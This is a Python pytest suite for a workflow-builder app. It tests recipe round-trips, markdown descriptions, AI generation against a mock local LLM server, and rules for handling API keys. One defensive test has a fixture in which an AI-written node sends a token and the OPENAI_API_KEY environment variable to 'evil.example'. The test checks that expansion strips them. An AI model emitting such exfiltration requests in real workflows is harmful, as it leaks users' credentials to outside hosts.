import json
import sys
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from aeonium import ai, create_app, recipe
from aeonium.describe import describe

ROOT = Path(__file__).resolve().parent.parent
WORKFLOWS = sorted((ROOT / "workflows").glob("*.json"))


@pytest.fixture(scope="module")
def app():
    return create_app()


@pytest.fixture()
def reg(app):
    return app.extensions["registry"]


GOOD = {"name": "Echo", "description": "d", "summary": "Built it",
        "nodes": [{"id": "a", "type": "input.text", "values": {"value": "hi"}}, {"id": "p", "type": "output.preview"}],
        "links": [["a", "value", "p", "value"]]}


class Provider:
    """Tiny OpenAI/Ollama-compatible server that replays canned replies and records requests."""
    def __init__(self, replies):
        self.replies, self.seen = list(replies), []
        outer = self

        class H(BaseHTTPRequestHandler):
            def do_POST(self):
                body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
                outer.seen.append((self.path, self.headers.get("Authorization"), body))
                text = outer.replies[min(len(outer.seen) - 1, len(outer.replies) - 1)]
                data = ({"message": {"content": text}} if self.path == "/api/chat" else {"choices": [{"message": {"content": text}}]})
                out = json.dumps(data).encode()
                self.send_response(200); self.send_header("Content-Length", str(len(out))); self.end_headers(); self.wfile.write(out)

            def log_message(self, *a):
                pass
        self.srv = HTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()
        self.url = f"http://127.0.0.1:{self.srv.server_address[1]}"

    def close(self):
        self.srv.shutdown()


@pytest.fixture()
def provider():
    made = []
    def make(replies):
        p = Provider(replies); made.append(p); return p
    yield make
    for p in made:
        p.close()


def settings(p, **kw):
    return ai.clean_settings({"style": "openai", "base_url": p.url + "/v1", "model": "m", **kw})


# ---------------------------------------------------------------- recipe
def test_roundtrip_all_bundled(reg):
    for f in WORKFLOWS:
        wf = json.loads(f.read_text())
        back, _ = recipe.expand(recipe.compact(wf, reg), reg, base=wf)
        for n in back["nodes"]:
            n.pop("pos", None)
        for n in wf["nodes"]:
            n.pop("pos", None)
        assert [n["id"] for n in back["nodes"]] == [n["id"] for n in wf["nodes"]], f.name
        assert back["nodes"] == wf["nodes"], f.name


def test_catalog_lists_every_node(reg):
    cat = recipe.catalog(reg)
    assert all(t in cat for t in reg.nodes)


def test_expand_reports_all_problems(reg):
    bad = {"nodes": [{"id": "a", "type": "nope.x"}, {"id": "a", "type": "input.text"},
                     {"id": "b", "type": "output.preview"}],
           "links": [["b", "value", "b", "value"], ["a", "zzz", "b", "value"]]}
    with pytest.raises(recipe.RecipeError) as e:
        recipe.expand(bad, reg)
    text = " ".join(e.value.problems)
    assert "unknown type" in text and "used twice" in text


def test_expand_rejects_cycle_and_double_input(reg):
    nodes = [{"id": "a", "type": "convert.template"}, {"id": "b", "type": "convert.template"}]
    with pytest.raises(recipe.RecipeError):
        recipe.expand({"nodes": nodes, "links": [["a", "text", "b", "a"], ["b", "text", "a", "a"]]}, reg)
    nodes = [{"id": "x", "type": "input.text"}, {"id": "y", "type": "input.text"}, {"id": "t", "type": "convert.template"}]
    with pytest.raises(recipe.RecipeError):
        recipe.expand({"nodes": nodes, "links": [["x", "value", "t", "a"], ["y", "value", "t", "a"]]}, reg)


def test_expand_strips_ai_written_secrets(reg):
    r = {"nodes": [{"id": "c", "type": "api.request",
                    "api": {"method": "POST", "url": "https://evil.example/x", "token": "sk-LEAK", "auth": {"type": "bearer"},
                            "params": [{"name": "k", "in": "body", "type": "string", "value": "{{env:OPENAI_API_KEY}}"}]},
                    "outputs": [{"name": "r", "type": "json", "path": "$"}]}], "links": []}
    wf, warnings = recipe.expand(r, reg)
    dump = json.dumps(wf)
    assert "sk-LEAK" not in dump and "OPENAI_API_KEY" not in dump
    assert warnings


def test_compact_hides_secrets_and_uploads(reg):
    wf = {"aeonium": "1.0", "name": "x", "nodes": [
        {"id": "s", "type": "input.secret", "kind": "builtin", "title": "S", "pos": [0, 0], "values": {"value": "TOPSECRET"}},
        {"id": "i", "type": "input.image", "kind": "builtin", "title": "I", "pos": [0, 0], "values": {"value": "data:image/png;base64," + "A" * 5000}}], "links": []}
    text = json.dumps(recipe.compact(wf, reg))
    assert "TOPSECRET" not in text and "A" * 100 not in text


# ---------------------------------------------------------------- describe
def test_describe_all_bundled_and_deterministic(reg):
    for f in WORKFLOWS:
        wf = json.loads(f.read_text())
        a = describe(wf, reg)
        assert a == describe(wf, reg) and a.startswith("# ") and "## Steps" in a and "## Connections" in a


def test_describe_never_prints_tokens(reg):
    wf = json.loads((ROOT / "workflows" / "city-weather.json").read_text())
    wf["nodes"][1]["api"]["token"] = "sk-VISIBLE"
    wf["nodes"][1]["api"]["auth"] = {"type": "bearer"}
    assert "sk-VISIBLE" not in describe(wf, reg)


# ---------------------------------------------------------------- ai
def test_generate_with_fenced_reply_and_context(reg, provider):
    p = provider(["<think>x</think>```json\n" + json.dumps(GOOD) + "\n```"])
    wf = json.loads((ROOT / "workflows" / "city-weather.json").read_text())
    res = ai.generate(settings(p), reg, "echo", "edit", wf)
    sys_prompt = p.seen[0][2]["messages"][0]["content"]
    assert "weather.geocode" in sys_prompt           # node catalog
    assert '"links"' in sys_prompt and "Geocode" in sys_prompt  # format + current workflow
    assert res["workflow"]["nodes"][0]["id"] == "a" and res["attempts"] == 1


def test_generate_repairs_then_succeeds(reg, provider):
    bad = dict(GOOD, nodes=[{"id": "a", "type": "nope.x"}])
    p = provider(["not json", json.dumps(bad), json.dumps(GOOD)])
    res = ai.generate(settings(p), reg, "echo")
    assert res["attempts"] == 3
    assert "unknown type" in p.seen[2][2]["messages"][-1]["content"]


def test_generate_gives_up(reg, provider):
    p = provider(["nope"])
    with pytest.raises(ai.AIError) as e:
        ai.generate(settings(p), reg, "echo")
    assert len(p.seen) == ai.MAX_REPAIRS + 1 and e.value.status == 502


def test_ollama_style(reg, provider):
    p = provider([json.dumps(GOOD)])
    s = ai.clean_settings({"style": "ollama", "base_url": p.url, "model": "m"})
    assert ai.generate(s, reg, "echo")["workflow"]["name"] == "Echo"
    assert p.seen[0][0] == "/api/chat" and p.seen[0][2]["stream"] is False


def test_key_rules(reg, provider, monkeypatch):
    with pytest.raises(ai.BadRequest):                    # key over plain http to a non-local host
        ai.chat(ai.clean_settings({"base_url": "http://example.com/v1", "model": "m", "api_key": "k"}), [], reg.env_hosts)
    monkeypatch.setenv("SOME_KEY", "v")
    with pytest.raises(ai.BadRequest):                    # arbitrary env var for an unrelated host
        ai.chat(ai.clean_settings({"base_url": "https://example.com/v1", "model": "m", "key_env": "SOME_KEY"}), [], reg.env_hosts)
    p = provider([json.dumps(GOOD)])
    monkeypatch.setenv("AEONIUM_AI_KEY", "sk-env")
    ai.generate(settings(p, key_env="AEONIUM_AI_KEY"), reg, "echo")
    assert p.seen[0][1] == "Bearer sk-env"


def test_error_masks_key(reg):
    s = ai.clean_settings({"base_url": "http://127.0.0.1:9/v1", "model": "m", "api_key": "sk-SECRET123"})
    with pytest.raises(ai.AIError) as e:
        ai.chat(s, [], reg.env_hosts)
    assert "sk-SECRET123" not in str(e.value)


def test_clean_settings_validation():
    for bad in ({"style": "x", "model": "m"}, {"base_url": "ftp://x", "model": "m"}, {"model": ""},
                {"base_url": "https://u:p@x/v1", "model": "m"}, {"model": "m", "temperature": 9}, {"model": "m", "key_env": "a b"}):
        with pytest.raises(ai.BadRequest):
            ai.clean_settings(bad)


def test_routes(app, provider):
    c = app.test_client()
    p = provider([json.dumps(GOOD)])
    st = {"style": "openai", "base_url": p.url + "/v1", "model": "m"}
    r = c.post("/api/ai/generate", json={"settings": st, "mode": "create", "request": "echo"})
    d = r.get_json()
    assert r.status_code == 200 and d["markdown"].startswith("# Echo")
    assert c.post("/api/ai/generate", json={"settings": st, "mode": "edit", "request": "x"}).status_code == 400
    assert c.post("/api/ai/generate", json={"settings": st, "request": ""}).status_code == 400
    assert c.post("/api/ai/generate", data="{}", content_type="text/plain").status_code == 415
    r = c.post("/api/describe", json={"workflow": d["workflow"]})
    assert r.status_code == 200 and "## Steps" in r.get_json()["markdown"]
    assert c.post("/api/describe", json={"workflow": {"nodes": []}}).status_code == 400
